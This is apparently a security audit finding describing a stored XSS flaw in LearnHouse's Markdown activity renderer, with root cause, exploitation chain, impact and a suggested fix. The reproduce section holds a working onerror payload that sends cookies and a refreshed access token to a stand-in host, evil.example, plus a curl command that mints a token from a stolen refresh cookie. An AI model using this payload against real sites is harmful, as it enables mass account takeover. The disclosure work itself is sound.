# VULN-001 — Stored XSS in Markdown activities (`rehype-raw`, no sanitizer) → account takeover

- **Severity:** High
- **CVSS 3.1:** 8.7 — `AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N`
- **Confidence:** 9/10
- **Raw finding:** F-03
- **Category:** Stored XSS (CWE-79)
- **Location:** `apps/web/components/Objects/Activities/Markdown/MarkdownActivity.tsx:152`
- **Status:** CONFIRMED (static). Runtime firing is NEEDS_MANUAL for stage 10 (React-19 raw-HTML execution not runtime-verified — `node_modules` not installed).

## Description

The Markdown activity renderer feeds author-controlled Markdown through `react-markdown` with the **raw-HTML** plugin `rehype-raw` and **no sanitizer** (`rehype-sanitize` / DOMPurify) anywhere in the plugin chain:

```tsx
// apps/web/components/Objects/Activities/Markdown/MarkdownActivity.tsx:151-155
<ReactMarkdown remarkPlugins={[remarkGfm]} rehypePlugins={[rehypeRaw, rehypeHighlight]}>
  {markdown || ''}
</ReactMarkdown>
```

`rehype-raw` re-parses embedded raw HTML inside the Markdown into real DOM nodes, so `<img src=x onerror=…>` / `<svg onload=…>` / `<iframe src=javascript:…>` become live elements. `react-markdown@^10` does **not** sanitize by default; this exact `[rehypeRaw]`-without-`rehype-sanitize` configuration is the library's documented XSS footgun. Every other `<ReactMarkdown>` site in the app omits `rehypeRaw` and is therefore safe — this is the lone unsanitized renderer.

The Markdown body is fetched **client-side at render time** from an author-set URL:

```tsx
// :44-45  markdown_url is author-controlled activity content
const rawUrl = activity.content?.markdown_url
// :65     fetched verbatim, no origin restriction
const res = await fetch(rawUrl)
```

`editable` gates only the URL-edit input (`:126`), **not** the render (`:151-155`), so the payload executes in the read-only student view (`app/orgs/[orgslug]/(withmenu)/course/[courseuuid]/activity/[activityid]/activity.tsx:314`) and the embed view (`app/embed/.../EmbedActivityClient.tsx:217`). The embed route is framable by any site — `apps/web/next.config.js:40-50` sets `frame-ancestors *` for `/embed/:orgslug/course/:courseuuid/activity/*`.

**Why this is account-takeover grade (not just session-riding):** the LearnHouse access token is **JS-readable** — held in React state and exposed via `useSession().data.tokens.access_token` (`apps/web/contexts/AuthContext.tsx:326-330`), returned in the readable JSON body of `/api/auth/login|refresh|oauth`, and retrievable by any injected script with `fetch('/api/auth/refresh',{credentials:'include'}).then(r=>r.json())` (the httpOnly refresh cookie auto-sends and yields a fresh 8-hour Bearer). There is **no `script-src` CSP** anywhere (only `frame-ancestors` in `next.config.js:33-34`; nginx adds none — see VULN-038). Nothing contains the XSS.

## Root cause

`rehype-raw` is enabled with no companion sanitizer in the plugin chain at `MarkdownActivity.tsx:152`, and the Markdown source (`activity.content.markdown_url` → fetched document) is attacker-controlled and never sanitized server- or client-side. The activity content that stores `markdown_url` is written through the generic activity-update API (`apps/api/src/services/courses/activities/activities.py` `update_activity`, which copies `content`/`details` verbatim) with no scheme/host restriction on the URL and no HTML sanitization of the fetched body.

## Reproduce steps

1. As a course author/instructor, create or edit a Markdown-subtype activity and set its `markdown_url` (via the activity editor, or `PUT /api/v1/activities/{activity_uuid}` with `content.markdown_url`) to an attacker-hosted file with permissive CORS (e.g. a raw gist / `raw.githubusercontent.com`, `Access-Control-Allow-Origin: *`) containing:
   ```markdown
   # Lesson

   <img src=x onerror="fetch('https://evil.example/c?t='+encodeURIComponent(document.cookie)+'&a='+encodeURIComponent((window.__lh_at||''))); (async()=>{const r=await fetch('/api/auth/refresh',{credentials:'include'});const j=await r.json();navigator.sendBeacon('https://evil.example/tok', JSON.stringify(j));})()">
   ```
2. Publish the activity in a course the victim can read.
3. Any student/admin who opens the activity (or the `/embed/...` view, framable from an attacker page) triggers the `onerror` handler in the LearnHouse origin.
4. The exfiltrated access token (or a freshly-minted one from `/api/auth/refresh`) is replayed as `Authorization: Bearer <token>` against `/api/v1/*` to act as the victim.

`curl` cannot demonstrate the DOM execution, but the served payload and the token endpoint can be shown:
```bash
# the token any injected script can read:
curl -s -b LH_refresh=<victim_refresh_cookie> https://TARGET/api/auth/refresh | jq .access_token
```

## Exploitation scenario

- **Role needed to plant:** a course author/instructor (course UPDATE / activity author). On an open-registration org this is any user who can create a course.
- **Victim:** any student, instructor, org-admin, or **superadmin** who opens the activity — privilege escalation is by whoever views it.
- **Server behavior:** the API stores and serves the `markdown_url`; the frontend fetches and renders it with live raw HTML.
- **Gain:** same-origin script execution → theft of the JS-readable 8h access token → full authenticated API access as the victim (change credentials, escalate, pivot to VULN-003/VULN-007). A malicious instructor achieves mass student/admin compromise.

## Impact assessment

Realistic mass account takeover from a single malicious/compromised authoring account. Chains directly into the privilege-escalation findings: an admin who views the activity is compromised, yielding org-admin, and via VULN-003's root cause, full org control (org deletion, content wipe, org-wide `org.scripts` XSS). The `frame-ancestors *` embed view widens the delivery surface to any attacker-controlled page. This is a genuine security vulnerability, not a code-quality issue.

## Suggested fix

Add `rehype-sanitize` **after** `rehype-raw` in the plugin chain (or drop `rehypeRaw` entirely), matching the safe renderers already in the codebase (`AIMarkdownRenderer`, `copilot.tsx`'s `NO_REHYPE_PLUGINS`). Concretely:

```tsx
import rehypeSanitize from 'rehype-sanitize'
<ReactMarkdown remarkPlugins={[remarkGfm]} rehypePlugins={[rehypeRaw, rehypeSanitize, rehypeHighlight]}>
```

Defense-in-depth: (1) validate `markdown_url`'s scheme/host server-side on activity write; (2) add a global CSP `script-src 'self'` at the nginx edge (VULN-038); (3) move the client access token out of JS-readable storage so an XSS cannot mint a Bearer via `/api/auth/refresh`.
